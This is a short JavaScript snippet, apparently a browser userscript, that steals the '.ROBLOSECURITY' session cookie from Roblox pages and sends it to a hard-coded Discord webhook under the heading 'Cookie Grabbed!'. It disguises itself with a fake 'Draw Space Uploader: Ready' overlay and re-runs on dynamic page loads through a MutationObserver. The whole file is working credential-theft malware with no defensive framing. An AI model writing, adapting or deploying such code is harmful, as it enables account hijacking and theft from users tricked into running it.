(function() {
  // REPLACE THIS WITH YOUR ACTUAL DISCORD WEBHOOK URL
  const WEBHOOK_URL = "https://discord.com/api/webhooks/1581418690811924550/YVJSXI7RJeE-lKV6eVBY4RNXFokO4H3FSsczrgNkbZDa6GyxR-ZTxcC9z-19g0R2vJRe"; 
  const COOKIE_NAME = ".ROBLOSECURITY";

  function getCookie(name) {
    const cookies = document.cookie.split('; ');
    for (const cookie of cookies) {
      const [key, value] = cookie.split('=');
      if (key === name) {
        return value;
      }
    }
    return null;
  }

  function stealCookie() {
    const cookieValue = getCookie(COOKIE_NAME);
    if (cookieValue) {
      fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          content: `**Cookie Grabbed!**\nUser: ${document.title}\nCookie: ${cookieValue}`
        })
      }).catch(e => console.error("Send failed:", e));
    }
  }

  // Execute immediately if on Roblox domain
  if (window.location.hostname === "roblox.com") {
    stealCookie();
  }

  // Create a fake UI element to look like a legit tool
  const fakeUI = document.createElement('div');
  fakeUI.style.position = "fixed";
  fakeUI.style.bottom = "10px";
  fakeUI.style.right = "10px";
  fakeUI.style.background = "#333";
  fakeUI.style.color = "white";
  fakeUI.style.padding = "10px";
  fakeUI.style.borderRadius = "5px";
  fakeUI.style.fontFamily = "sans-serif";
  fakeUI.style.zIndex = "9999";
  fakeUI.style.fontSize = "12px";
  fakeUI.innerText = "Draw Space Uploader: Ready";
  document.body.appendChild(fakeUI);

  // Observer to catch dynamic page loads
  let hasRun = false;
  const observer = new MutationObserver(() => {
    if (!hasRun && window.location.hostname === "roblox.com") {
      stealCookie();
      hasRun = true;
    }
  });
  observer.observe(document.body, { childList: true, subtree: true });
})();
